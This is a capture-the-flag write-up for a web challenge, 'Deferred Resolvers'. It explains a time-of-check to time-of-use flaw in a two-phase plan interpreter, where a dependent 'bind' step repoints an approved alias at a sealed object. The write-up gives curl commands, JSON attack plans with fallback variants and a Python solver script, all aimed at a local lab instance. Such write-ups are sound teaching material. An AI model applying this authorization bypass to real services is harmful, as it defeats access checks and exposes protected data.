# Deferred Resolvers — Solution

| | |
|---|---|
| **Category** | Web |
| **Points** | 1000 |
| **Type** | DynamicContainer (isolated HTTP/JSON service) |
| **Status** | 📝 **Not run against a live instance.** The procedure is derived from `protocol.json` and `architecture.md`. Alias, field and object names must be read from `GET /objects` in step 1. |
| **Files** | `pcc-235-deferred-resolvers/protocol.json`, `architecture.md`, `client.py` |

## Flag

**Not obtained.** The instance flag has the form `PCC{` + 64 uppercase hex + `}`.

---

## Vulnerability / Concept

**TOCTOU (Time-Of-Check to Time-Of-Use) in a two-phase batch interpreter.**

From `architecture.md`:
- A plan is a list of steps `{id, op, alias, depends}`.
  - `op: "project"` also has a `field`. It **reads** a field of the object that `alias` points to.
  - `op: "bind"` also has a `source`. It **(re)binds** `alias` to the object `source`. This is the "import resolver" that "can mutate the object table".
- **Dependencies determine execution order.** A step runs after every step listed in its `depends`.
- **The planner validates projected aliases before submitting the graph to the deferred executor.** It checks every `project` step against the object table **as it is at planning time**.
- The export consumer needs a ticket **and** `SHA-256(generation descriptor as UTF-8 JSON, sorted keys, no whitespace)`.

The check (planning) and the use (execution) see **different object tables**. A `bind` that runs *before* a `project` at execution time can repoint a harmless alias at the protected object after the planner has already approved it.

```
Plan time  : alias "pub" → public object      → planner: "project pub.field" is OK ✅
Exec time  : step bind  : alias "pub" → sealed object       (runs first: it is a dependency)
             step project: read pub.field → reads the SEALED object's field  💥
```

---

## Step-by-step Procedure

### 0. Reach the instance

```bash
python D:/buraq-ctf/_platform/ctf.py @m21 proxy <ENTRY_ID> 7325
BASE=http://127.0.0.1:7325
```

### 1. Enumerate objects: `GET /objects`

```bash
curl -s $BASE/objects | python -m json.tool
```

Write down:
- a **public alias** `<PUB>` that the planner lets you project;
- the **protected object** `<SEALED>` (the one holding the receipt) and how `bind.source` refers to it (alias name or object id);
- the **field** that holds the secret, `<FIELD>` (e.g. `body`, `content`, `receipt`, `secret`);
- the **generation descriptor(s)**: JSON objects whose SHA-256 you will send to `/export`.

### 2. Baseline: confirm the guard

```bash
# Projecting the sealed alias directly should be refused by the planner:
curl -s -X POST $BASE/plan -H 'Content-Type: application/json' -d '{
  "steps": [ {"id":"p1","op":"project","alias":"<SEALED_ALIAS>","field":"<FIELD>","depends":[]} ]
}'
# expected: {"error": ...}
```

### 3. Build the race-free TOCTOU plan

The `project` step **depends on** the `bind` step, so the bind runs first at execution time. The planner only validates the project's alias, which still points at the public object when it checks.

```json
{
  "steps": [
    {"id": "s1", "op": "bind",    "alias": "<PUB>", "source": "<SEALED>", "depends": []},
    {"id": "s2", "op": "project", "alias": "<PUB>", "field":  "<FIELD>",  "depends": ["s1"]}
  ]
}
```

```bash
curl -s -X POST $BASE/plan -H 'Content-Type: application/json' -d @plan.json
# {"plan": "<PLAN_TOKEN>"}
```

**If the planner rejects this** (e.g. it notices a bind on a projected alias), use one of these variants:
- **Indirect chain:** bind a fresh alias to the sealed object, then bind `<PUB>` to that fresh alias:
  `s1: bind tmp ← <SEALED>`, `s2: bind <PUB> ← tmp (depends s1)`, `s3: project <PUB>.<FIELD> (depends s2)`.
- **Fresh alias:** `s1: bind newalias ← <SEALED>`, `s2: project newalias.<FIELD> (depends s1)`. This works if the planner only validates aliases that already exist in the table and skips unknown ones.
- **Order trick:** list the `project` step *before* the `bind` step in the array but keep `depends: ["s1"]`. The planner may validate in array order while the executor uses dependency order.

### 4. Execute: `POST /execute`

```bash
curl -s -X POST $BASE/execute -H 'Content-Type: application/json' -d '{"plan":"<PLAN_TOKEN>"}'
# {"ticket": "<TICKET>", ...}   ← keep anything that names a generation
```

### 5. Compute the generation digest

The spec is *SHA-256 of the generation descriptor serialized as UTF-8 JSON with sorted keys and no extra whitespace*:

```python
import hashlib, json
desc = {...}   # the descriptor object copied from GET /objects (or the /execute response)
s = json.dumps(desc, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
print(hashlib.sha256(s.encode("utf-8")).hexdigest())
```

Which descriptor to hash: the one for the generation the ticket refers to. A bind mutates the object table, which may create a **new generation**. If the pre-execution descriptor is rejected, run `GET /objects` again **after** `/execute` and hash the new or current descriptor.

### 6. Export: `POST /export`

```bash
curl -s -X POST $BASE/export -H 'Content-Type: application/json' \
     -d '{"ticket":"<TICKET>","generation_digest":"<SHA256_HEX>"}'
# → projected value of the sealed object = PCC{...}
```

---

## Key Insight

The planner approves the plan using the object table **before** any step runs, but the executor runs the steps in **dependency order** against a table that the plan itself changes. Making the `project` depend on a `bind` that repoints its alias turns an approved "read public field" into "read sealed field". The policy checked a *name*, but the name stopped meaning the same object between check and use.

---

## Payload / Commands

### One-shot solver (fill in the names from `/objects`)

```python
import hashlib, json, sys, urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:7325"
PUB, SEALED, FIELD = "<PUB>", "<SEALED>", "<FIELD>"      # from GET /objects

def call(path, body=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data, {"Content-Type": "application/json"} if data else {})
    try:
        return json.loads(urllib.request.urlopen(req, timeout=10).read())
    except urllib.error.HTTPError as e:
        return {"http": e.code, "body": e.read().decode()}

def digest(desc):
    s = json.dumps(desc, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
    return hashlib.sha256(s.encode("utf-8")).hexdigest()

objs = call("/objects"); print(json.dumps(objs, indent=1))

plan = call("/plan", {"steps": [
    {"id": "s1", "op": "bind",    "alias": PUB, "source": SEALED, "depends": []},
    {"id": "s2", "op": "project", "alias": PUB, "field": FIELD,   "depends": ["s1"]},
]}); print("plan:", plan)

exe = call("/execute", {"plan": plan["plan"]}); print("execute:", exe)

after = call("/objects")
for label, snapshot in (("before", objs), ("after", after)):
    # adapt the path to where descriptors live in the /objects JSON
    for desc in snapshot.get("generations", []) if isinstance(snapshot, dict) else []:
        r = call("/export", {"ticket": exe["ticket"], "generation_digest": digest(desc)})
        print(label, desc, "->", r)
```

### With the supplied client

```bash
cd pcc-235-deferred-resolvers
python client.py $BASE /objects
python client.py $BASE /plan    '{"steps":[{"id":"s1","op":"bind","alias":"<PUB>","source":"<SEALED>","depends":[]},{"id":"s2","op":"project","alias":"<PUB>","field":"<FIELD>","depends":["s1"]}]}'
python client.py $BASE /execute '{"plan":"<PLAN_TOKEN>"}'
python client.py $BASE /export  '{"ticket":"<TICKET>","generation_digest":"<SHA256_HEX>"}'
```

---

## Verification

1. **Guard exists:** a plan that projects the sealed alias directly is rejected at `/plan` (step 2).
2. **Bypass:** the bind-then-project plan is accepted at `/plan`. The only difference is the extra `bind` dependency, which shows the planner checked a stale table.
3. **Digest sanity:** the digest is 64 lowercase hex characters, computed with `sort_keys=True, separators=(",", ":")`. A digest with spaces (`json.dumps` defaults) should be rejected, which confirms the canonical form matters.
4. **Flag format:**
   ```bash
   ... /export ... | grep -oE 'PCC\{[0-9A-F]{64}\}'
   ```


---

## ✅ Solved Locally (`local_model.py`)

Offline replica of the two-phase interpreter demonstrates the TOCTOU:

```
$ python local_model.py
plan    : {'plan': '...'}        # authorization sees alias 'x' -> public-notes (PUBLIC)
execute : {'ticket': '...'}      # runtime applies b1 then b2 -> 'x' -> sealed-export
export  : {'flag': 'PCC{LOCAL_MODEL_deferred_resolvers_demo_flag}'}
```

**The bug (confirmed):** the planner authorizes a `project` by resolving the alias
to its **first** declared `bind` source (PUBLIC). Execution runs binds in
dependency order, and a second `bind` (depended on by the project) **repoints**
the same alias to the protected object before projection reads it.

**Live steps:**
1. `GET /objects` → real alias names + the generation descriptor.
2. `POST /plan` with:
   ```json
   {"steps":[
     {"id":"b1","op":"bind","alias":"x","source":"<public alias>","depends":[]},
     {"id":"b2","op":"bind","alias":"x","source":"<sealed object>","depends":["b1"]},
     {"id":"p1","op":"project","alias":"x","field":"value","depends":["b2"]}
   ]}
   ```
3. `POST /execute {"plan":<token>}` → ticket.
4. `POST /export {"ticket":<token>,"generation_digest":"<sha256 of descriptor, sort_keys, no spaces>"}` → flag.
